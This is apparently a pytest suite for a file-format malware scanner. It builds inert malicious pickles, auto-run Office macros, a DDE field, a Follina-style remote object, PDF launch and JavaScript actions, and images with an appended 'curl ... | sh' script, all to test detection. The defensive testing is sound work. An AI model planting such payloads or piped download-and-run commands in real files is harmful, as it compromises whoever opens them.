"""Model files, office documents, PDFs and images: what runs on open, read without opening.

The inputs are built here, byte by byte, from the published format specifications (MS-CFB,
MS-OVBA, the pickle opcode set, PNG/JPEG/GIF). Nothing is ever loaded: a pickle that names
`os.system` is inert until something unpickles it, and nothing in this module does.
"""

from __future__ import annotations

import collections
import io
import os
import pickle
import struct
import zipfile
import zlib
from dataclasses import replace
from pathlib import Path

import pytest

from cordon_scanner import Scanner
from cordon_scanner.analysis.formats import FormatError, documents, media, ole, pickles
from cordon_scanner.detect.binary.formats import FormatDetector
from cordon_scanner.foundation.config.settings import Config
from cordon_scanner.foundation.files.windows import BytesWindows
from cordon_scanner.foundation.limits import DEFAULT_LIMITS
from kits.formatkit import FormatKit, Reduces
from support import requires_forked_workers


class FormatsHelpers:
    """Helpers for test_formats.py."""

    @staticmethod
    def _scan(tmp_path: Path, files: dict[str, bytes]):
        for name, data in files.items():
            path = tmp_path / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(data)
        return Scanner(Config()).scan(tmp_path)

    @staticmethod
    def _rules(result) -> dict[str, list]:
        found: dict[str, list] = collections.defaultdict(list)
        for finding in result.findings:
            found[finding.rule_id].append(finding)
        return found

    @staticmethod
    def _write(directory: Path, name: str, data: bytes) -> Path:
        (directory / name).write_bytes(data)
        return directory


# -- pickles -------------------------------------------------------------------------------------


class TestPickles:
    def test_a_reduce_to_os_system_is_named(self) -> None:
        for protocol in (0, 2, 4, 5):
            report = pickles.PickleReader.read(
                pickle.dumps(Reduces(os.system, "true"), protocol=protocol)
            )
            assert any(i.dangerous and i.name == "system" for i in report.imports), protocol

    def test_an_ordinary_model_pickle_is_recognised(self) -> None:
        report = pickles.PickleReader.read(
            pickle.dumps(collections.OrderedDict(a=[1, 2]), protocol=4)
        )
        assert report.imports
        assert all(i.recognised and not i.dangerous for i in report.imports)

    def test_a_decoy_string_between_the_names_does_not_hide_the_import(self) -> None:
        stream = (
            b"\x80\x04"
            + b"\x8c\x02os\x94"
            + b"\x8c\x06system\x94"
            + b"\x8c\x05decoy0"  # pushed, then POPped
            + b"\x93"
            + b"\x8c\x04true\x85R."
        )
        [found] = pickles.PickleReader.read(stream).imports
        assert (found.module, found.name) == ("os", "system")

    def test_names_fetched_back_from_the_memo_are_followed(self) -> None:
        stream = b"\x80\x04\x8c\x02os\x94\x8c\x06system\x9400h\x00h\x01\x93\x8c\x04true\x85R."
        [found] = pickles.PickleReader.read(stream).imports
        assert found.dotted == "os.system"

    def test_the_import_is_still_found_when_the_file_was_read_in_part(self) -> None:
        whole = pickle.dumps([Reduces(os.system, "true"), list(range(5000))], protocol=4)
        report = pickles.PickleReader.read(whole[: len(whole) // 2], truncated=True)
        assert report.partial
        assert any(i.dangerous for i in report.imports)

    def test_a_pytorch_zip_is_opened(self) -> None:
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w", zipfile.ZIP_STORED) as archive:
            archive.writestr(
                "archive/data.pkl", pickle.dumps(Reduces(os.system, "true"), protocol=2)
            )
            archive.writestr("archive/data/0", b"\x00" * 64)
        raw = buffer.getvalue()
        assert pickles.PickleReader.looks_like_pickle(raw)
        assert any(
            i.dangerous and i.member == "archive/data.pkl"
            for i in pickles.PickleReader.read(raw).imports
        )
        # Read in part: no central directory, so the local headers are walked instead.
        cut = raw[: raw.index(b"archive/data/0")]
        assert any(i.dangerous for i in pickles.PickleReader.read(cut, truncated=True).imports)

    def test_bytes_that_are_not_a_pickle_are_refused(self) -> None:
        with pytest.raises(FormatError):
            pickles.PickleReader.read(b"\xff\xfe not a pickle")

    def test_a_pickle_of_any_opcode_count_is_read_whole(self) -> None:
        # 100,000 memoised strings: well past any per-count cap, read to the end, with the memo
        # holding 8 bytes an entry (the string's offset), none of the text.
        data = pickle.dumps([f"word {n} pronounced" for n in range(100_000)], protocol=4)
        report = pickles.PickleReader.read(data)
        assert report.pickles == 1 and not report.partial and report.refusal is None
        assert 0 < report.memo_bytes <= 8 * 100_002

    @staticmethod
    def stack_global(module: str, attribute: str) -> bytes:
        """A protocol-4 pickle that memoises `module` and `attribute`, pops them, and imports
        through GETs of the memo: the import resolves only if the memo kept both names."""

        def unicode(value: str) -> bytes:
            raw = value.encode("utf-8")
            return b"X" + struct.pack("<I", len(raw)) + raw

        return (
            b"\x80\x04"
            + unicode(module)
            + b"\x94"
            + unicode(attribute)
            + b"\x94"  # MEMOIZE both
            + b"00"  # POP, POP
            + b"h\x00"
            + b"h\x01"  # BINGET 0, BINGET 1
            + b"\x93"  # STACK_GLOBAL
            + b"."
        )

    def test_a_long_named_module_imported_through_the_memo_still_resolves(self) -> None:
        module = "vendor_" + "x" * 2_000 + ".loader"
        report = pickles.PickleReader.read(self.stack_global(module, "run"))
        assert [i.dotted for i in report.imports] == [module + ".run"]
        assert not report.partial

    def test_a_module_named_as_no_identifier_resolves_through_the_memo(self, tmp_path) -> None:
        # `__import__("evil-mod")` imports evil-mod.py, so the name must come back exactly, and
        # the import must be graded as the one made directly: same rule, same severity.
        through_memo = self.stack_global("evil-mod", "run")
        direct = b"\x80\x02cevil-mod\nrun\n."  # protocol 2, GLOBAL
        assert [i.dotted for i in pickles.PickleReader.read(through_memo).imports] == [
            "evil-mod.run"
        ]
        (tmp_path / "memo.pkl").write_bytes(through_memo)
        (tmp_path / "direct.pkl").write_bytes(direct)
        result = Scanner(Config.default().with_overrides(use_cache=False)).scan(tmp_path)
        graded = {
            f.location.path: (f.rule_id, f.severity)
            for f in result.findings
            if f.rule_id.endswith("PICKLE_IMPORT.001") or f.rule_id.endswith("PICKLE_EXEC.001")
        }
        assert set(graded) == {"memo.pkl", "direct.pkl"}, graded
        assert graded["memo.pkl"] == graded["direct.pkl"], graded

    def test_names_past_the_memo_bound_are_reported_not_dropped_silently(self, monkeypatch) -> None:
        monkeypatch.setattr(pickles, "MAX_MEMO_BYTES", 8)  # one entry: the second memoise overflows
        report = pickles.PickleReader.read(self.stack_global("a_module_of_some_length", "attr"))
        assert report.partial and report.refusal and "memo exceeds" in report.refusal
        assert report.imports and report.imports[0].module == "<unresolved>"

    @requires_forked_workers
    def test_the_memo_overflow_is_an_operational_finding(self, tmp_path, monkeypatch) -> None:
        monkeypatch.setattr(pickles, "MAX_MEMO_BYTES", 8)
        (tmp_path / "model.pkl").write_bytes(self.stack_global("a_module_of_some_length", "attr"))
        result = Scanner(Config.default().with_overrides(use_cache=False)).scan(tmp_path)
        rules = {f.rule_id for f in result.findings}
        assert "OPERATIONAL.FORMAT.UNREADABLE" in rules, sorted(rules)
        assert not result.content_complete

    def test_a_command_module_reached_through_an_attribute_chain_is_dangerous(self) -> None:
        # `torch.serialization` does `import os`, so a pickle GETs `os` off it and calls `system`:
        # the dotted name is torch.serialization.os.system, which a direct module match misses.
        reached = pickles.PickleImport("torch", "serialization.os.system", 0, "")
        assert reached.dangerous and reached.always
        # A real helper on the same module, with no command component, is left alone.
        assert not pickles.PickleImport("torch", "serialization.load", 0, "").dangerous

    def test_a_callable_dangerous_by_name_is_caught_wherever_it_comes_from(self) -> None:
        # `execfile` re-exported under a debugger shim runs a file all the same.
        shim = pickles.PickleImport("_pydev_bundle._pydev_execfile", "execfile", 0, "")
        assert shim.dangerous and shim.always

    def test_pathlib_file_writes_are_dangerous_but_a_stored_path_is_not(self) -> None:
        # Writing, deleting or re-linking a path on load is a payload; holding a path is not.
        assert pickles.PickleImport("pathlib", "Path.write_text", 0, "").always
        assert pickles.PickleImport("pathlib", "Path.unlink", 0, "").always
        assert not pickles.PickleImport("pathlib", "Path", 0, "").dangerous

    def test_reconstruction_primitives_are_dual_use_not_load_and_run(self) -> None:
        # getattr/setattr, functools.partial, the operator/types helpers and dill's own rebuild
        # module are how benign model files reconstruct objects: dangerous but dual-use, reported as
        # an unexplained import rather than the load-and-run block.
        partial = pickles.PickleImport("functools", "partial", 0, "")
        assert partial.dangerous and partial.dual and not partial.always
        fetched = pickles.PickleImport("builtins", "getattr", 0, "")
        assert fetched.dual and not fetched.always
        assert pickles.PickleImport("dill._dill", "_create_function", 0, "").dual
        # A real command import stays load-and-run even beside the primitives.
        assert pickles.PickleImport("os", "system", 0, "").always

    def test_a_payload_appended_after_a_decoy_stream_is_read(self) -> None:
        # A benign first stream (a lone integer) that STOPs, then the real pickle appended after it
        # (PickleBall `coldwaterq_inject_calc.pt`). Both streams are walked.
        report = pickles.PickleReader.read(
            pickle.dumps(1234, protocol=2) + pickle.dumps(Reduces(os.system, "true"), protocol=2)
        )
        assert report.pickles >= 2
        assert any(i.dangerous and i.name == "system" for i in report.imports)

    def test_trailing_bytes_that_are_not_a_pickle_do_not_raise(self) -> None:
        # A clean pickle followed by raw bytes (a tensor blob): the trailing data ends the file, it
        # does not make the read fail.
        report = pickles.PickleReader.read(pickle.dumps([1, 2, 3], protocol=2) + b"\x00" * 32)
        assert report.pickles == 1
        assert not any(i.dangerous for i in report.imports)


class TestPicklesInAScan:
    def test_a_dangerous_model_is_malware(self, tmp_path) -> None:
        found = FormatsHelpers._rules(
            FormatsHelpers._scan(
                tmp_path, {"model.pkl": pickle.dumps(Reduces(os.system, "true"), protocol=4)}
            )
        )
        [hit] = found["MALWARE.MODEL.PICKLE_EXEC.001"]
        assert "system" in hit.message

    def test_an_unfamiliar_import_is_reported_below_malware(self, tmp_path) -> None:
        raw = b"\x80\x02cmy_lab.tools\nbuild\nq\x00)Rq\x01."
        found = FormatsHelpers._rules(FormatsHelpers._scan(tmp_path, {"model.pkl": raw}))
        assert not found["MALWARE.MODEL.PICKLE_EXEC.001"]
        [hit] = found["SUSPECT.MODEL.PICKLE_IMPORT.001"]
        assert "my_lab.tools.build" in hit.message

    def test_a_generic_bin_file_is_not_read_as_a_pickle(self, tmp_path) -> None:
        result = FormatsHelpers._scan(tmp_path, {"firmware.bin": bytes(range(256)) * 4})
        assert not [f for f in result.findings if f.detector == "formats"]
        assert result.complete

    def test_an_unreadable_pickle_leaves_the_scan_incomplete(self, tmp_path) -> None:
        # a pickle (it reaches an import: a GLOBAL whose name has no closing newline, which
        # pickle.load imports before it fails) that the reader cannot read. Bytes no loader runs
        # (`\xff\x00\x01 garbage`) are no pickle, said and complete (test_not_a_pickle, item 27).
        result = FormatsHelpers._scan(tmp_path, {"weights.pkl": b"ccollections\nOrderedDict"})
        assert "OPERATIONAL.FORMAT.UNREADABLE" in FormatsHelpers._rules(result)
        assert not result.complete

    def test_a_pickle_that_writes_a_file_on_load_is_malware(self, tmp_path) -> None:
        raw = pickle.dumps(Reduces(Path.write_text, "payload"), protocol=4)
        found = FormatsHelpers._rules(FormatsHelpers._scan(tmp_path, {"w.pkl": raw}))
        assert found["MALWARE.MODEL.PICKLE_EXEC.001"]

    def test_a_model_rebuilt_only_with_dual_use_helpers_is_reported_below_malware(
        self, tmp_path
    ) -> None:
        # functools.partial alone -- an object-reconstruction primitive, no command import.
        raw = b"\x80\x02cfunctools\npartial\nq\x00)Rq\x01."
        found = FormatsHelpers._rules(FormatsHelpers._scan(tmp_path, {"model.pkl": raw}))
        assert not found["MALWARE.MODEL.PICKLE_EXEC.001"]
        [hit] = found["SUSPECT.MODEL.PICKLE_IMPORT.001"]
        assert "functools.partial" in hit.message


class TestLargeModelArchives:
    """A PyTorch model too large to hold in memory stores `data.pkl` after the prefix every rule
    reads; it is reached through the zip's index on disk (`archive_source`)."""

    @staticmethod
    def _torch_zip(pkl: bytes, *, blob: int = 0) -> bytes:
        # `blob` bytes of tensor data before data.pkl push it past a small prefix, as a real
        # checkpoint's storages do.
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w", zipfile.ZIP_STORED) as archive:
            if blob:
                archive.writestr("m/data/0", b"\x00" * blob)
            archive.writestr("m/data.pkl", pkl)
        return buffer.getvalue()

    def test_a_pickle_past_the_prefix_is_read_through_the_index(self) -> None:
        raw = self._torch_zip(pickle.dumps(Reduces(os.system, "true"), protocol=2), blob=4096)
        report = FormatDetector._pickles_from_disk(BytesWindows(raw), True)
        assert report is not None
        assert any(i.dangerous and i.name == "system" for i in report.imports)

    def test_a_zip_with_no_pickle_is_empty_not_unreadable(self) -> None:
        # A non-model zip that was routed here (a large `.bin`) clears rather than being unreadable.
        report = FormatDetector._pickles_from_disk(
            BytesWindows(self._torch_zip(b"", blob=16)), True
        )
        assert report is not None and report.imports == []

    def test_bytes_that_are_not_a_zip_are_not_a_report(self) -> None:
        assert (
            FormatDetector._pickles_from_disk(BytesWindows(b"PK\x03\x04 not a real zip"), True)
            is None
        )

    def test_a_truncated_model_on_disk_is_scanned_through_its_index(self, tmp_path) -> None:
        # The whole path: a file larger than the prefix, so the loader truncates it and records a
        # disk `archive_source`, and the detector reads data.pkl from the end.
        raw = self._torch_zip(pickle.dumps(Reduces(os.system, "true"), protocol=2), blob=8192)
        (tmp_path / "pytorch_model.bin").write_bytes(raw)
        config = Config(limits=replace(DEFAULT_LIMITS, max_file_bytes=2048))
        found = FormatsHelpers._rules(Scanner(config).scan(tmp_path))
        assert found["MALWARE.MODEL.PICKLE_EXEC.001"]

    def test_a_large_benign_model_on_disk_is_not_blocked(self, tmp_path) -> None:
        raw = self._torch_zip(
            pickle.dumps(collections.OrderedDict(a=[1, 2]), protocol=2), blob=8192
        )
        (tmp_path / "pytorch_model.bin").write_bytes(raw)
        config = Config(limits=replace(DEFAULT_LIMITS, max_file_bytes=2048))
        found = FormatsHelpers._rules(Scanner(config).scan(tmp_path))
        assert not found["MALWARE.MODEL.PICKLE_EXEC.001"]


# -- OLE and VBA ---------------------------------------------------------------------------------


class TestVbaDecompression:
    def test_the_specification_example_with_copy_tokens(self) -> None:
        """MS-OVBA 3.2.2, which exercises copy tokens across bit-count widths."""
        compressed = bytes.fromhex(
            "012FB000236161616263646582660070616768696A01380861"
            "6B6C00306D6E6F700671027004107273747576107778797A003C"
        )
        assert (
            ole.VbaSource.decompress(compressed)
            == b"#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa"
        )

    def test_a_copy_token_before_its_chunk_is_refused(self) -> None:
        with pytest.raises(FormatError):
            ole.VbaSource.decompress(b"\x01\x03\xb0\x01\x00\x70")

    def test_the_output_budget_holds(self, monkeypatch) -> None:
        monkeypatch.setattr(ole, "MAX_SOURCE_BYTES", 100)
        with pytest.raises(FormatError):
            ole.VbaSource.decompress(FormatKit.ovba_literal(b"A" * 400))


class TestCompoundFiles:
    def test_modules_are_found_and_decompressed(self) -> None:
        source = 'Sub AutoOpen()\r\n  Shell "calc"\r\nEnd Sub\r\n'
        [module] = ole.VbaSource.vba_modules(ole.CompoundFile(FormatKit.vba_project(source)))
        assert module.name == "Module1"
        assert "Shell" in module.source

    def test_an_unreadable_dir_falls_back_to_the_attribute_search(self) -> None:
        cache = b"\xcc" * 40
        code = FormatKit.ovba_literal(
            b'Attribute VB_Name = "M"\r\nSub Document_Open()\r\nEnd Sub\r\n'
        )
        raw = FormatKit.compound({"VBA/dir": b"\x00\x01\x02", "VBA/M": cache + code})
        [module] = ole.VbaSource.vba_modules(ole.CompoundFile(raw))
        assert "Document_Open" in module.source

    def test_a_sector_loop_is_refused(self) -> None:
        raw = bytearray(FormatKit.vba_project("Sub X()\r\nEnd Sub\r\n"))
        struct.pack_into("<I", raw, 512 + 4 * 3, 3)  # the module's sector points at itself
        with pytest.raises(FormatError):
            ole.VbaSource.vba_modules(ole.CompoundFile(bytes(raw)))

    def test_a_small_stream_is_read_from_the_ministream(self) -> None:
        raw = bytearray(FormatKit.compound({"Data": b"x" * 64}))
        # Rewrite it as a mini stream: cutoff 4096, root owns a one-sector mini stream at
        # sector 2 whose first 64-byte mini sector is the data, mini FAT at sector 3.
        struct.pack_into("<I", raw, 0x38, 4096)
        struct.pack_into("<II", raw, 0x3C, 3, 1)
        fat_offset = 512
        struct.pack_into("<II", raw, fat_offset + 8, 0xFFFFFFFE, 0xFFFFFFFE)
        root = 512 + 512
        struct.pack_into("<IQ", raw, root + 116, 2, 64)
        stream = root + 128
        struct.pack_into("<IQ", raw, stream + 116, 0, 64)
        minifat = struct.pack("<I", 0xFFFFFFFE) + b"\xff" * 508
        raw = raw[: 512 * 4] + minifat
        cfb = ole.CompoundFile(bytes(raw))
        [entry] = cfb.find("Data")
        assert cfb.open(entry) == b"x" * 64


# -- office documents ----------------------------------------------------------------------------


class TestOfficeDocuments:
    def test_an_auto_open_macro_that_runs_a_program(self) -> None:
        raw = FormatKit.ooxml(
            {
                "word/vbaProject.bin": FormatKit.vba_project(
                    'Sub AutoOpen()\r\n  Shell "cmd /c whoami"\r\nEnd Sub\r\n'
                )
            }
        )
        kinds = {s.kind for s in documents.DocumentReader.read(raw, "report.docm").signals}
        assert {"macro", "auto_exec"} <= kinds

    def test_a_macro_that_runs_nothing_by_itself_is_only_a_macro(self) -> None:
        raw = FormatKit.ooxml(
            {
                "xl/vbaProject.bin": FormatKit.vba_project(
                    'Sub Tidy()\r\n  Shell "calc"\r\nEnd Sub\r\n'
                )
            }
        )
        kinds = {s.kind for s in documents.DocumentReader.read(raw, "book.xlsm").signals}
        assert kinds == {"macro"}

    def test_an_ole_document_with_macros(self) -> None:
        raw = FormatKit.vba_project(
            'Sub Workbook_Open()\r\n  CreateObject("WScript.Shell")\r\nEnd Sub\r\n', prefix=""
        )
        kinds = {s.kind for s in documents.DocumentReader.read(raw, "legacy.xls").signals}
        assert "auto_exec" in kinds

    def test_a_remote_template(self) -> None:
        raw = FormatKit.ooxml(
            {
                "word/_rels/settings.xml.rels": FormatKit.relationship(
                    "attachedTemplate", "https://cdn.example.net/t.dotm"
                )
            }
        )
        [signal] = documents.DocumentReader.read(raw, "report.docx").signals
        assert signal.kind == "remote_object"
        assert "https://cdn.example.net" in signal.detail

    def test_the_follina_object_form(self) -> None:
        raw = FormatKit.ooxml(
            {
                "word/_rels/document.xml.rels": FormatKit.relationship(
                    "oleObject", "mhtml:https://cdn.example.net/x.html!x-usc:y"
                )
            }
        )
        assert [s.kind for s in documents.DocumentReader.read(raw, "report.docx").signals] == [
            "remote_object"
        ]

    def test_hyperlinks_and_internal_relationships_are_ordinary(self) -> None:
        raw = FormatKit.ooxml(
            {
                "word/_rels/document.xml.rels": FormatKit.relationship(
                    "hyperlink", "https://example.org/"
                ),
                "word/_rels/settings.xml.rels": FormatKit.relationship(
                    "attachedTemplate", "Normal.dotm", external=False
                ),
            }
        )
        assert documents.DocumentReader.read(raw, "report.docx").signals == []

    def test_a_dde_field(self) -> None:
        body = '<w:document><w:r><w:instrText xml:space="preserve"> DDEAUTO c:\\\\x\\\\cmd.exe "/k calc"</w:instrText></w:r></w:document>'
        raw = FormatKit.ooxml({"word/document.xml": body})
        assert [s.kind for s in documents.DocumentReader.read(raw, "memo.docx").signals] == ["dde"]

    def test_an_excel_4_macro_sheet(self) -> None:
        raw = FormatKit.ooxml({"xl/macrosheets/sheet1.xml": "<xm:macrosheet/>"})
        assert [s.kind for s in documents.DocumentReader.read(raw, "book.xlsm").signals] == [
            "macro_sheet"
        ]


class TestPdf:
    def test_open_action_javascript_hidden_in_an_object_stream_with_escaped_names(self) -> None:
        hidden = zlib.compress(
            b"<</Type/Catalog/OpenAction 5 0 R>> <</S/J#61vaScript/JS(app.alert(1))>>"
        )
        raw = (
            b"%PDF-1.7\n4 0 obj<</Type/ObjStm/Filter/FlateDecode/Length "
            + str(len(hidden)).encode()
            + b">>stream\n"
            + hidden
            + b"\nendstream endobj\n%%EOF"
        )
        kinds = {s.kind for s in documents.DocumentReader.read(raw, "invoice.pdf").signals}
        assert kinds == {"pdf_auto_action"}

    def test_launch_and_an_embedded_executable(self) -> None:
        raw = (
            b"%PDF-1.4\n1 0 obj<</Type/Action/S/Launch/F(cmd.exe)>>endobj\n"
            b"2 0 obj<</Type/Filespec/F(invoice.exe)/EF<</F 3 0 R>>>>endobj\n"
            b"3 0 obj<</Type/EmbeddedFile/Length 2>>stream\nMZ\nendstream endobj\n%%EOF"
        )
        kinds = {s.kind for s in documents.DocumentReader.read(raw, "invoice.pdf").signals}
        assert kinds == {"pdf_launch", "pdf_embedded_executable"}

    def test_javascript_without_an_open_action(self) -> None:
        raw = b"%PDF-1.4\n1 0 obj<</S/JavaScript/JS(this.print())>>endobj\n%%EOF"
        assert [s.kind for s in documents.DocumentReader.read(raw, "form.pdf").signals] == [
            "pdf_javascript"
        ]

    def test_a_link_annotation_is_ordinary(self) -> None:
        raw = b"%PDF-1.4\n1 0 obj<</Type/Annot/Subtype/Link/A<</S/URI/URI(https://example.org/)>>>>endobj\n%%EOF"
        assert documents.DocumentReader.read(raw, "manual.pdf").signals == []

    def test_the_inflation_budget_is_shared_across_streams(self, monkeypatch) -> None:
        monkeypatch.setattr(documents, "MAX_INFLATED_BYTES", 1000)
        body = zlib.compress(b"\x00" * 100_000)
        stream = b"1 0 obj<</Filter/FlateDecode>>stream\n" + body + b"\nendstream endobj\n"
        report = documents.DocumentReader.read(b"%PDF-1.4\n" + stream * 3, "big.pdf")
        assert report.partial


class TestRtf:
    def test_an_auto_updating_object(self) -> None:
        raw = rb"{\rtf1{\object\objemb\objupdate{\*\objclass Word.Document.8}{\*\objdata 0105}}}"
        assert [s.kind for s in documents.DocumentReader.read(raw, "cv.rtf").signals] == [
            "rtf_object"
        ]

    def test_the_equation_editor_class_hex_encoded_in_objdata(self) -> None:
        raw = (
            b"{\\rtf1{\\object\\objemb{\\*\\objdata 01050000"
            + b"Equation.3".hex().encode()
            + b"}}}"
        )
        [signal] = documents.DocumentReader.read(raw, "cv.rtf").signals
        assert "equation.3" in signal.detail

    def test_plain_rtf_is_ordinary(self) -> None:
        assert documents.DocumentReader.read(rb"{\rtf1\ansi Hello}", "note.rtf").signals == []


class TestDocumentsInAScan:
    def test_findings_and_severities(self, tmp_path) -> None:
        files = {
            "docs/report.docm": FormatKit.ooxml(
                {
                    "word/vbaProject.bin": FormatKit.vba_project(
                        'Sub AutoOpen()\r\n  Shell "calc"\r\nEnd Sub\r\n'
                    )
                }
            ),
            "docs/plain.docx": FormatKit.ooxml({"word/document.xml": "<w:document/>"}),
        }
        found = FormatsHelpers._rules(FormatsHelpers._scan(tmp_path, files))
        [hit] = found["SUSPECT.DOCUMENT.AUTO_EXEC.001"]
        assert hit.location.path == "docs/report.docm"
        assert "AutoOpen" in hit.message and "Shell" in hit.message
        assert not found["SUSPECT.DOCUMENT.MACRO.001"], "the auto-exec finding subsumes it"


# -- images --------------------------------------------------------------------------------------


class TestImageTrailers:
    @pytest.mark.parametrize(
        "build", [FormatKit.png, FormatKit.jpeg, FormatKit.gif], ids=["png", "jpeg", "gif"]
    )
    def test_a_clean_image_has_no_trailer(self, build) -> None:
        assert media.ImageTrailers.trailer(build()) is None

    def test_a_jpeg_thumbnail_end_marker_is_not_the_end(self) -> None:
        assert media.ImageTrailers.trailer(FormatKit.jpeg(thumbnail=True)) is None

    @pytest.mark.parametrize(
        "build", [FormatKit.png, FormatKit.jpeg, FormatKit.gif], ids=["png", "jpeg", "gif"]
    )
    def test_an_appended_archive_is_named(self, build) -> None:
        found = media.ImageTrailers.trailer(build(b"PK\x03\x04" + b"\x00" * 64))
        assert found is not None and found.looks_like == "a zip archive"

    def test_an_appended_script(self) -> None:
        found = media.ImageTrailers.trailer(
            FormatKit.png(b"#!/bin/sh\ncurl -sSL https://updates.invalid/x | sh\n")
        )
        assert found is not None and found.looks_like == "a script"

    def test_padding_is_not_a_trailer(self) -> None:
        assert media.ImageTrailers.trailer(FormatKit.png(b"\x00" * 4096)) is None
        assert media.ImageTrailers.trailer(FormatKit.jpeg(b"\n" * 8)) is None

    def test_unrecognised_trailing_data_is_reported_low(self, tmp_path) -> None:
        found = FormatsHelpers._rules(
            FormatsHelpers._scan(
                tmp_path, {"photo.png": FormatKit.png(os.urandom(0) + bytes(range(1, 200)))}
            )
        )
        [hit] = found["SUSPECT.MEDIA.TRAILING_DATA.001"]
        assert hit.severity.name == "LOW"

    def test_a_png_without_iend_is_unreadable(self) -> None:
        with pytest.raises(FormatError):
            media.ImageTrailers.trailer(FormatKit.png()[:-12])


class TestRiskyPdfLinks:
    @pytest.mark.parametrize(
        "target",
        [
            "javascript:app.alert(1)",
            "file:///C:/Windows/System32/cmd.exe",
            "\\\\\\\\attacker.invalid\\\\share\\\\a.lnk",
            "search-ms:query=invoice&crumb=location:\\\\\\\\attacker.invalid",
            "https://cdn.example.net/update.exe",
            "https://cdn.example.net/setup.msi?ref=mail",
        ],
    )
    def test_a_risky_target(self, target) -> None:
        raw = b"%PDF-1.4\n1 0 obj<</S/URI/URI(" + target.encode() + b")>>endobj\n%%EOF"
        assert [s.kind for s in documents.DocumentReader.read(raw, "a.pdf").signals] == [
            "pdf_risky_uri"
        ]

    def test_an_ordinary_link_is_not(self) -> None:
        raw = b"%PDF-1.4\n1 0 obj<</S/URI/URI(https://example.org/docs/install.html)>>endobj\n%%EOF"
        assert documents.DocumentReader.read(raw, "a.pdf").signals == []


class TestZipAndOpaqueTrailers:
    def _zip(self) -> bytes:
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as archive:
            archive.writestr("a.txt", "hello\n")
            archive.comment = b"built by the release job"
        return buffer.getvalue()

    def test_a_zip_comment_is_not_a_trailer(self) -> None:
        assert media.ImageTrailers.trailer(self._zip()) is None

    def test_a_script_after_the_end_record(self) -> None:
        found = media.ImageTrailers.trailer(
            self._zip() + b"#!/bin/sh\ncurl -sSL https://updates.invalid/x | sh\n"
        )
        assert found is not None and found.format == "ZIP" and found.looks_like == "a script"

    def test_a_large_random_trailer_is_opaque(self, tmp_path) -> None:
        import random

        noise = random.Random(7).randbytes(8192)  # noqa: S311 - test data, not a secret
        found = media.ImageTrailers.trailer(FormatKit.png(noise))
        assert found is not None and found.opaque
        result = Scanner(Config()).scan(
            FormatsHelpers._write(tmp_path, "banner.png", FormatKit.png(noise))
        )
        assert "SUSPECT.MEDIA.OPAQUE_TRAILER.001" in {f.rule_id for f in result.findings}

    def test_an_image_with_trailing_data_under_test_material_is_reported_at_low(
        self, tmp_path
    ) -> None:
        import random

        noise = random.Random(7).randbytes(8192)  # noqa: S311 - test data, not a secret
        result = FormatsHelpers._scan(tmp_path, {"tests/fixtures/banner.png": FormatKit.png(noise)})
        found = FormatsHelpers._rules(result)["SUSPECT.MEDIA.OPAQUE_TRAILER.001"]
        assert [f.severity.name for f in found] == ["LOW"]
        assert "test material" in found[0].message

    def test_metadata_after_the_end_is_not_opaque(self) -> None:
        found = media.ImageTrailers.trailer(FormatKit.png(b"Software: an editor\n" * 300))
        assert found is not None and not found.opaque


class TestDetectorEdges:
    """The detector's edges: a unit that is not a file, a zip read from disk that holds more pickles
    than it reads or changes while read, and a finding in test material."""

    def test_a_unit_that_is_not_a_file_gives_nothing(self) -> None:
        assert tuple(FormatDetector().inspect(object(), None)) == ()  # type: ignore[arg-type]

    def test_a_zip_on_disk_holding_more_pickles_than_read_stops_at_the_bound(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(pickles, "MAX_PICKLES", 1)
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as archive:
            for name in ("a.pkl", "b.pkl", "c.txt"):
                archive.writestr(name, pickle.dumps([1, 2], protocol=4))
        report = FormatDetector._pickles_from_disk(BytesWindows(buffer.getvalue()), False)
        assert report is not None

    def test_a_zip_that_changes_while_read_gives_no_report(self) -> None:
        import contextlib

        from cordon_scanner.foundation.files.windows import WindowSource, WindowSourceChanged

        class Changing(WindowSource):
            size = 100

            @contextlib.contextmanager
            def reader(self):  # type: ignore[no-untyped-def]
                raise WindowSourceChanged
                yield

        assert FormatDetector._pickles_from_disk(Changing(), False) is None


class TestDetectorsOnUnitsTheyDoNotRead:
    def test_a_unit_that_is_not_a_file_gives_no_finding(self) -> None:
        from types import SimpleNamespace

        from cordon_scanner.detect.binary.detector import BinaryDetector
        from cordon_scanner.detect.binary.formats import FormatDetector

        unit = SimpleNamespace(path="pkg")
        assert list(FormatDetector().inspect(unit, None)) == []  # type: ignore[arg-type]
        assert list(BinaryDetector().inspect(unit, None)) == []  # type: ignore[arg-type]

    def test_a_later_strings_part_of_an_image_member_has_an_empty_head(self) -> None:
        from types import SimpleNamespace

        from cordon_scanner.detect.binary.detector import BinaryDetector

        assert (
            BinaryDetector.real_head("img!usr/bin/x!strings-2", SimpleNamespace(image=object()))
            == b""
        )  # type: ignore[arg-type]

    def test_rules_that_fail_to_place_or_to_build_are_refused_with_the_reason(
        self, monkeypatch
    ) -> None:
        from cordon_scanner.detect.binary.rule_engine import lang
        from cordon_scanner.detect.binary.rule_engine.lang import RuleError, Rules

        def broken(*args, **kwargs):
            raise ValueError("broken")

        with monkeypatch.context() as patch:
            patch.setattr(lang.Builder, "build", broken)
            with pytest.raises(RuleError, match="do not compile"):
                Rules.compile('rule r { strings: $a = "abc" condition: $a }')
        with monkeypatch.context() as patch:
            patch.setattr(lang.Strings, "place", staticmethod(broken))
            with pytest.raises(RuleError, match="do not parse"):
                Rules.compile('rule r { strings: $a = "abc" condition: $a }')
